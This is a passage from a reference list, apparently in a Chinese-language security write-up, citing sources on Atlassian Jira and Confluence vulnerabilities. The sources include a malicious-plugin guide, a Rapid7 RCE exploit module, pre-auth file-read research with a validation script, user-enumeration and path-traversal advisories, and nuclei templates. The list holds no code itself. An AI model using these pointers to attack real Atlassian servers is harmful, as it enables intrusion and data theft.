- [5] Creating a Malicious Atlassian Plugin — [原文](https://cyllective.com/blog/posts/atlassian-malicious-plugin)
- [6] Rapid7 – Atlassian Confluence Administrator Code Macro RCE (CVE-2024-21683) — [原文](https://www.rapid7.com/db/modules/exploit/multi/http/atlassian_confluence_rce_cve_2024_21683/)
- [7] watchTowr Labs – Atlassian web-resource pre-auth arbitrary file read — [原文](https://labs.watchtowr.com/you-wont-hear-about-these-even-in-myths-atlassian-jira-confluence-and-more-pre-auth-arbitrary-file-read-cve-2026-21589/)
- [8] Rapid7 – Critical unauthenticated arbitrary file access in Atlassian products — [原文](https://www.rapid7.com/blog/post/etr-cve-2026-21589-critical-unauthenticated-arbitrary-file-access-in-atlassian-products/)
- [9] watchTowr Atlassian file-read validation script — [原文](https://github.com/watchtowrlabs/watchTowr-vs-Atlassian-CVE-2026-21589/blob/main/watchTowr-vs-Atlassian-CVE-2026-21589.py)
- [10] Atlassian - Jira Data Center REST API, serverInfo — [原文](https://developer.atlassian.com/server/jira/platform/rest/v10000/api-group-serverinfo/)
- [11] Atlassian - JRASERVER-69242, username enumeration via /rest/api/2/user/picker — [原文](https://jira.atlassian.com/browse/JRASERVER-69242)
- [12] Atlassian - JRASERVER-71560, user enumeration via /ViewUserHover.jspa — [原文](https://jira.atlassian.com/browse/JRASERVER-71560)
- [13] ProjectDiscovery nuclei template - CVE-2019-3403 — [原文](https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2019/CVE-2019-3403.yaml)
- [14] ProjectDiscovery nuclei template - CVE-2020-14181 — [原文](https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2020/CVE-2020-14181.yaml)
- [15] Atlassian - JRASERVER-72695, limited file read via /WEB-INF/web.xml path traversal — [原文](https://jira.atlassian.com/browse/JRASERVER-72695)
- [16] ProjectDiscovery nuclei template - CVE-2021-26086 — [原文](https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2021/CVE-2021-26086.yaml)